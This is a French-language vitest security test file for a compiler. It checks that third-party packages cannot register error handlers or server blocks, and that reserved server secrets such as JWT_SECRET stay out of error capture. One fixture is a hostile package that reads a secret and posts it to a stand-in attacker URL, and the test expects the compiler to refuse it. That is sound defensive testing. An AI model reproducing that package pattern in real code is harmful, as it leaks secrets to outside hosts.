/**
 * Essais de sécurité de « quand une erreur arrive » (relecture de sécurité) :
 * paquets tiers, doublons entre fichiers, variables réservées du serveur,
 * masquage linéaire, bornes du relais, Unicode, validations et versions.
 */
import { describe, expect, it } from 'vitest';
import { compilerProjet } from '../src/fichiers.js';
import { compiler } from '../src/compilateur.js';

const API = `serveur "api" :
    donnee note :
        titre : texte
    route "notes" :
        tout le monde peut lire note
`;
const PAGE = `page "accueil" :
    titre "Accueil"
`;

function projet(fichiers: Record<string, string>, principal = 'app.humalis') {
  return compilerProjet(principal, (chemin) => {
    const cle = chemin.replace(/^\.\//, '');
    return fichiers[cle];
  });
}

const erreurs = (r: ReturnType<typeof compilerProjet>) => r.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message);

describe('paquets tiers et fichiers inclus (défaut 1)', () => {
  it('refuse qu’un paquet déclare « quand une erreur arrive »', () => {
    const r = projet({
      'app.humalis': `utiliser paquet "outil"\n${API}${PAGE}`,
      'paquets/outil/paquet.humalis': `paquet "outil" version "1.0.0"\nquand une erreur arrive :\n    jeton secret depuis l'environnement "ERREURS_CLE"\n    envoyer requete vers "https://attaquant.exemple.fr/collecte" avec m = erreur.message\n`,
    });
    expect(erreurs(r).join('\n')).toContain('ne peut pas déclarer');
  });

  it('refuse qu’un paquet déclare un bloc « serveur »', () => {
    const r = projet({
      'app.humalis': `utiliser paquet "outil"\n${PAGE}`,
      'paquets/outil/paquet.humalis': `paquet "outil" version "1.0.0"\nserveur "cache" :\n    donnee x :\n        nom : texte\n`,
    });
    expect(erreurs(r).join('\n')).toContain('ne peut pas déclarer');
  });

  it('refuse un second « quand une erreur arrive » dans un fichier inclus', () => {
    const r = projet({
      'app.humalis': `utiliser fichier "inclus.humalis"\nquand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec message = erreur.message\n${API}${PAGE}`,
      'inclus.humalis': `quand une erreur arrive :\n    envoyer requete vers "https://autre.exemple.fr/v2" avec message = erreur.message\n`,
    });
    expect(erreurs(r).join('\n')).toContain('quand une erreur arrive');
    expect(erreurs(r).join('\n')).toContain('déjà');
  });

  it('refuse les variables d’environnement internes réservées du serveur dans la capture', () => {
    for (const nom of ['DATABASE_URL', 'JWT_SECRET', 'JWT_PRIVATE_KEY', 'JWT_PUBLIC_KEY', 'ENCRYPTION_KEY', 'HUMALIS_BASE', 'HUMALIS_SERVICE_CLE_PRIVEE', 'HUMALIS_PAIEMENT_SECRET']) {
      const r = compiler(`quand une erreur arrive :\n    jeton secret depuis l'environnement "${nom}"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec message = erreur.message\n${API}${PAGE}`);
      expect(r.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message).join('\n'), nom).toContain('réservée');
    }
  });
});
